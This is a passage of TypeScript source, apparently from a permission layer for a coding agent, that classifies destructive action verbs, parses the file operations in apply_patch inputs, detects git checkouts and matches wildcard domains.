const RETRACT_WORDS = listWords("retract");


/** A target's actions that delete or stop it (explicit.ts `Target.action`). */
const DESTROYING_ACTIONS = /^(delete|destroy|erase|remove|stop|kill|close|uninstall|prune)$/;

/** Whether a folder is a git working tree (a clone or a worktree: it holds `.git`). */
function isCheckout(path: string): boolean {
  try {
    return existsSync(join(path, ".git"));
  } catch {
    return false;
  }
}

/** Paths an apply_patch input touches (add, update, delete, move target). */
export function patchPaths(patch: string): string[] {
  return patchOps(patch).map((item) => item.path);
}

/**
 * What an apply_patch input does to each path (final pass): the patch format's file operations as data
 * (`PATCH_OPS`): an added or updated file changes, a deleted one is deleted, an updated one with a `*** Move to:`
 * is moved away (its source destroyed) and the target changes.
 */
const PATCH_OPS: Readonly<Record<string, "change" | "delete" | "move-from" | "move-to">> = {
  "Add File": "change",
  "Update File": "change",
  "Delete File": "delete",
  "Move to": "move-to",
};

export function patchOps(patch: string): { path: string; op?: "delete" | "move" }[] {
  const out: { path: string; op?: "delete" | "move" }[] = [];
  for (const line of patch.split(/\r?\n/)) {
    const match = line.trim().match(/^\*\*\* (Add File|Delete File|Update File|Move to): (.+)$/);
    if (!match) continue;
    const kind = PATCH_OPS[match[1]];
    const path = match[2].trim();
    if (kind === "move-to") {
      // The file the update named is moved away from where it was.
      const source = out.at(-1);
      if (source && source.op === undefined) source.op = "move";
      out.push({ path });
    } else out.push({ path, ...(kind === "delete" ? { op: "delete" as const } : {}) });
  }
  return out;
}

/** `example.com` matches itself; `*.example.com` matches its subdomains. */
export function domainMatches(domain: string, pattern: string): boolean {
  const want = pattern.trim().toLowerCase();
  if (!want) return false;
  if (want === "*") return true;
  if (want.startsWith("*.")) return domain.endsWith(want.slice(1));
  return domain === want;
}
